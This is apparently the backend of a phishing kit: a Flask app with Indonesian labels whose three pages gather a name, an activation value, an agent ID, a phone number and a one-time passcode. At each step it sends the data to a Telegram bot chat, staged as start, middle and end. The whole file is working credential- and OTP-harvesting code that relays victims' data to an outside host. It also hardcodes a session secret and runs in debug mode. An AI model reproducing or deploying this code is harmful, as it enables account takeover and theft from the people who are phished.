from flask import Flask, render_template, request, redirect, session
import requests
import os

app = Flask(__name__)
app.secret_key = 'j1s34ft43utbu76'

TELEGRAM_BOT_TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN')
TELEGRAM_CHAT_ID = os.environ.get('TELEGRAM_CHAT_ID')

@app.route('/', methods=['GET', 'POST'])
def home():
    if request.method == 'POST':
        nama = request.form.get('nama')
        aktivasi = request.form.get('aktivasi')

        session['nama'] = nama
        session['aktivasi'] = aktivasi

        teks_awal = (
            "🔔DATA BARU (AWAL):\n"
            "───────────────────\n"
            f"🧾Nama :  {nama}\n"
            f"📡aktivasi :  {aktivasi}"
        )

        url = f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage'
        payload={'chat_id': TELEGRAM_CHAT_ID, 'text': teks_awal}

        requests.post(url, data=payload)

        return redirect('/login')
    return render_template('home.html')

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        ID_Agen = request.form.get('ID Agen')
        No_HP = request.form.get('No HP')

        session['ID Agen'] = ID_Agen
        session['No HP'] = No_HP

        nama = session.get('nama')
        aktivasi = session.get('aktivasi')

        teks_tengah = (
            "🔔DATA BARU (TENGAH):\n"
            "───────────────────\n"
            f"🧾Nama :  {nama}\n"
            f"📡aktivasi :  {aktivasi}\n"
            f"👤ID Agen: {ID_Agen}\n"
            f"📱No HP: {No_HP}"
        )

        url = f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage'
        payload={'chat_id': TELEGRAM_CHAT_ID, 'text': teks_tengah}

        requests.post(url, data=payload)

        return redirect('/otp')
    return render_template('login.html')

@app.route("/otp", methods=["GET", "POST"])
def otp():
    if request.method == 'POST':
        otp = request.form.get('otp')

        ID_Agen = session.get('ID Agen')
        No_HP = session.get('No HP')
        nama = session.get('nama')
        aktivasi = session.get('aktivasi')

        caption = (
            "🔔DATA BARU (AKHIR):\n"
            "───────────────────\n"
            f"🧾Nama :  {nama}\n"
            f"📡aktivasi :  {aktivasi}\n"
            f"👤ID Agen: {ID_Agen}\n"
            f"📱No HP: {No_HP}\n"
            f"🗝otp: {otp}"
        )

        requests.post(
                f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage',
                data={'chat_id': TELEGRAM_CHAT_ID, 'text': caption}
            )

        return '', 200
    return render_template('otp.html')

if __name__ == '__main__':
    app.run(debug=True)